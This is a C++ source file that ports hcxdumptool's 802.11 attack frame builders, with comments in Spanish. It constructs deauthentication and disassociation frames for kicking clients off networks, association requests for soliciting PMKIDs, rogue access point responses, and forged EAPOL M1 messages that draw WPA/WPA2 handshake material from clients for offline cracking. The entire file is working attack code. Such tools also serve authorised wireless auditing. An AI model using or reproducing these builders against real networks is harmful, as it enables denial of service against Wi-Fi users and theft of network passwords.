/*===========================================================================*/
/* attack.cpp — 802.11 attack frame builders (port of hcxdumptool).          */
/*===========================================================================*/
#include "attack.h"
#include <string.h>

namespace hcxpcap {

/* Dur/ID usado por hcxdumptool para tramas de gestión de ataque. */
#define ATTACK_DURATION 0x013a

size_t buildMgmtHdr(uint8_t *dst, uint8_t subtype,
                    const uint8_t *addr1, const uint8_t *addr2,
                    const uint8_t *addr3)
{
    dst[0] = (uint8_t)((subtype << 4) & 0xf0);  /* type=mgmt(0) + subtype */
    dst[1] = 0x00;
    dst[2] = (uint8_t)(ATTACK_DURATION & 0xff);
    dst[3] = (uint8_t)(ATTACK_DURATION >> 8);
    memcpy(dst + 4,  addr1, 6);
    memcpy(dst + 10, addr2, 6);
    memcpy(dst + 16, addr3, 6);
    dst[22] = 0x00;  /* sequence (en_sys_seq=false) */
    dst[23] = 0x00;
    return 24;
}

size_t buildDeauth(uint8_t *dst, const uint8_t *client, const uint8_t *ap,
                   uint16_t reason)
{
    size_t i = buildMgmtHdr(dst, 0x0c, client, ap, ap);  /* subtype deauth */
    dst[i++] = (uint8_t)(reason & 0xff);
    dst[i++] = (uint8_t)(reason >> 8);
    return i;
}

size_t buildDisassoc(uint8_t *dst, const uint8_t *client, const uint8_t *ap,
                     uint16_t reason)
{
    size_t i = buildMgmtHdr(dst, 0x0a, client, ap, ap);  /* subtype disassoc */
    dst[i++] = (uint8_t)(reason & 0xff);
    dst[i++] = (uint8_t)(reason >> 8);
    return i;
}

size_t buildAuthReq(uint8_t *dst, const uint8_t *ap, const uint8_t *client)
{
    size_t i = buildMgmtHdr(dst, 0x0b, ap, client, ap);  /* subtype auth */
    dst[i++] = 0x00; dst[i++] = 0x00;   /* algorithm: open system */
    dst[i++] = 0x01; dst[i++] = 0x00;   /* sequence: 1 */
    dst[i++] = 0x00; dst[i++] = 0x00;   /* status: success */
    return i;
}

/* Cuerpo del association request (hcxdumptool associationrequestdata):
 * supported rates + extended rates + RSN IE (CCMP/CCMP/PSK) + RM + op.
 * Al igual que hcxdumptool, el RSN IE NO lleva bloque PMKID: el PMKID lo
 * solicita la respuesta AP-less (M1 del AP), no el assoc request. */
static const uint8_t assoc_body[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x8c, 0x12, 0x98, 0x24,
    0x32, 0x04, 0xb0, 0x48, 0x60, 0x6c,
    0x30, 0x14, 0x01, 0x00,             /* RSN IE: tag, len=20, version */
    0x00, 0x0f, 0xac, 0x04,             /* group cipher CCMP */
    0x01, 0x00,
    0x00, 0x0f, 0xac, 0x04,             /* pairwise CCMP */
    0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02,             /* AKM PSK */
    0x80, 0x00,                         /* RSN capabilities */
    0x46, 0x05, 0x7b, 0x00, 0x02, 0x00, 0x00,
    0x3b, 0x04, 0x51, 0x51, 0x53, 0x54
};

/* Offsets de los selectores dentro de `assoc_body` (RSN IE fija):
 * group cipher, pairwise cipher y AKM. */
#define ASSOC_RSN_GROUP_OFF    20
#define ASSOC_RSN_PAIRWISE_OFF 26
#define ASSOC_RSN_AKM_OFF      32

size_t buildAssocReq(uint8_t *dst, const uint8_t *ap, const uint8_t *client,
                     const uint8_t *essid, uint8_t essid_len,
                     const uint8_t *gcs, const uint8_t *pcs, const uint8_t *akm)
{
    size_t i = buildMgmtHdr(dst, 0x00, ap, client, ap);  /* subtype assoc req */
    dst[i++] = 0x31; dst[i++] = 0x04;   /* capability */
    dst[i++] = 0x05; dst[i++] = 0x00;   /* listen interval */
    dst[i++] = 0x00; dst[i++] = essid_len;  /* SSID IE */
    if (essid_len != 0 && essid != nullptr) {
        memcpy(dst + i, essid, essid_len);
        i += essid_len;
    }
    /* copiar el cuerpo y parchear los selectores RSN con los del AP; si no se
     * pudieron parsear, queda el fallback CCMP/CCMP/PSK de assoc_body. */
    uint8_t body[sizeof(assoc_body)];
    memcpy(body, assoc_body, sizeof(body));
    if (gcs != nullptr && pcs != nullptr && akm != nullptr) {
        memcpy(body + ASSOC_RSN_GROUP_OFF,    gcs, 4);
        memcpy(body + ASSOC_RSN_PAIRWISE_OFF, pcs, 4);
        memcpy(body + ASSOC_RSN_AKM_OFF,      akm, 4);
    }
    memcpy(dst + i, body, sizeof(body));
    i += sizeof(body);
    return i;
}

size_t buildNull(uint8_t *dst, const uint8_t *ap, const uint8_t *client)
{
    dst[0] = 0x48;                       /* type=DATA(2), subtype=NULL-function(0x4) */
    dst[1] = 0x01;                       /* to_ds=1 (cliente -> AP) */
    dst[2] = (uint8_t)(ATTACK_DURATION & 0xff);
    dst[3] = (uint8_t)(ATTACK_DURATION >> 8);
    memcpy(dst + 4,  ap, 6);             /* addr1 = BSSID */
    memcpy(dst + 10, client, 6);         /* addr2 = cliente (SA) */
    memcpy(dst + 16, ap, 6);             /* addr3 = BSSID */
    dst[22] = 0x00;  /* sequence (en_sys_seq=false) */
    dst[23] = 0x00;
    return 24;
}

/*---------------------------------------------------------------------------*/
/* Rogue AP (AP-less real): builders de CUERPO de trama, sin cabecera MAC.  */
/*---------------------------------------------------------------------------*/

size_t buildDataHdr(uint8_t *dst, const uint8_t *addr1, const uint8_t *addr2,
                    const uint8_t *addr3)
{
    dst[0] = 0x08;                       /* type=DATA(2), subtype=DATA(0) */
    dst[1] = 0x02;                       /* from_ds=1 */
    dst[2] = (uint8_t)(ATTACK_DURATION & 0xff);
    dst[3] = (uint8_t)(ATTACK_DURATION >> 8);
    memcpy(dst + 4,  addr1, 6);          /* DA = cliente */
    memcpy(dst + 10, addr2, 6);          /* BSSID (nuestro AP) */
    memcpy(dst + 16, addr3, 6);          /* BSSID */
    dst[22] = 0x00;  /* sequence (en_sys_seq=false) */
    dst[23] = 0x00;
    return 24;
}

size_t buildProbeResp(uint8_t *dst, const uint8_t *essid, uint8_t essid_len,
                      uint8_t channel)
{
    size_t i = 0;
    /* 12 bytes fijos: timestamp(8) + beacon interval(2) + capability(2).
     * Valores de hcxdumptool (HCXTXBEACONINTERVAL=0x0400, HCXTXCAPABILITY=0x1431). */
    memset(dst + i, 0, 8); i += 8;                    /* timestamp = 0 */
    dst[i++] = 0x00; dst[i++] = 0x04;                 /* beacon interval (LE) */
    dst[i++] = 0x31; dst[i++] = 0x14;                 /* capability (LE) */

    /* SSID IE antes de las rates, con el SSID objetivo */
    dst[i++] = 0x00;
    dst[i++] = essid_len;
    if (essid_len != 0 && essid != nullptr) {
        memcpy(dst + i, essid, essid_len);
        i += essid_len;
    }

    /* supported rates */
    static const uint8_t rates1[] = {
        0x01, 0x08, 0x02, 0x04, 0x0b, 0x16, 0x0c, 0x12, 0x18, 0x24
    };
    memcpy(dst + i, rates1, sizeof(rates1)); i += sizeof(rates1);

    /* DS parameter set: canal actual */
    dst[i++] = 0x03; dst[i++] = 0x01; dst[i++] = channel;

    /* extended supported rates */
    static const uint8_t rates2[] = {0x32, 0x04, 0x30, 0x48, 0x60, 0x6c};
    memcpy(dst + i, rates2, sizeof(rates2)); i += sizeof(rates2);

    /* RSN IE (CCMP/CCMP/PSK, sin PMKID) — igual que en assoc_body */
    static const uint8_t rsn[] = {
        0x30, 0x14, 0x01, 0x00,
        0x00, 0x0f, 0xac, 0x04,
        0x01, 0x00,
        0x00, 0x0f, 0xac, 0x04,
        0x01, 0x00,
        0x00, 0x0f, 0xac, 0x02,
        0x80, 0x00
    };
    memcpy(dst + i, rsn, sizeof(rsn)); i += sizeof(rsn);
    return i;
}

size_t buildAuthResp(uint8_t *dst)
{
    /* open system, sequence=2, status=success */
    dst[0] = 0x00; dst[1] = 0x00;   /* algorithm */
    dst[2] = 0x02; dst[3] = 0x00;   /* sequence = 2 */
    dst[4] = 0x00; dst[5] = 0x00;   /* status */
    return 6;
}

size_t buildAssocResp(uint8_t *dst)
{
    size_t i = 0;
    /* capability + status + AID (hcxdumptool HCXTXCAPABILITY/HCXTXAID) */
    dst[i++] = 0x31; dst[i++] = 0x14;   /* capability (LE) */
    dst[i++] = 0x00; dst[i++] = 0x00;   /* status = success */
    dst[i++] = 0x01; dst[i++] = 0xc0;   /* AID = 0xc001 (LE) */

    static const uint8_t rates[] = {
        0x01, 0x08, 0x02, 0x04, 0x0b, 0x16, 0x0c, 0x12, 0x18, 0x24,
        0x32, 0x04, 0x30, 0x48, 0x60, 0x6c
    };
    memcpy(dst + i, rates, sizeof(rates)); i += sizeof(rates);
    return i;
}

/* EAPOL M1 común a WPA1/WPA2: LLC/SNAP + EAPOL + key material + resto en cero. */
static size_t buildEapolM1(uint8_t *dst, const uint8_t *anonce, uint16_t replay,
                           bool wpa2)
{
    /* LLC/SNAP + EAPOL header + key descriptor + keyinfo + keylen */
    static const uint8_t hdr_wpa2[] = {
        0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e,
        0x02, 0x03, 0x00, 0x5f, 0x02, 0x00, 0x8a, 0x00, 0x10
    };
    static const uint8_t hdr_wpa1[] = {
        0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e,
        0x01, 0x03, 0x00, 0x5f, 0xfe, 0x00, 0x89, 0x00, 0x20
    };
    const uint8_t *hdr = wpa2 ? hdr_wpa2 : hdr_wpa1;
    size_t i = 0;
    memcpy(dst + i, hdr, 17); i += 17;              /* offsets [0x00..0x10] */

    /* replay counter (8 bytes): los primeros 6 en cero, replay_hi en [0x17]
     * y replay_lo en [0x18] (offsets de hcxdumptool). */
    memset(dst + i, 0, 6); i += 6;
    dst[i++] = (uint8_t)(replay >> 8);
    dst[i++] = (uint8_t)(replay & 0xff);

    /* ANONCE en [0x19..0x38] */
    memcpy(dst + i, anonce, 32); i += 32;

    /* resto en cero: keyiv(16)+keyrsc(8)+keyid(8)+keymic(16)+keydatalen(2) */
    memset(dst + i, 0, 16 + 8 + 8 + 16 + 2); i += 16 + 8 + 8 + 16 + 2;
    return i;
}

size_t buildEapolM1Wpa2(uint8_t *dst, const uint8_t *anonce, uint16_t replay)
{
    return buildEapolM1(dst, anonce, replay, true);
}

size_t buildEapolM1Wpa1(uint8_t *dst, const uint8_t *anonce, uint16_t replay)
{
    return buildEapolM1(dst, anonce, replay, false);
}

} /* namespace hcxpcap */
/*===========================================================================*/
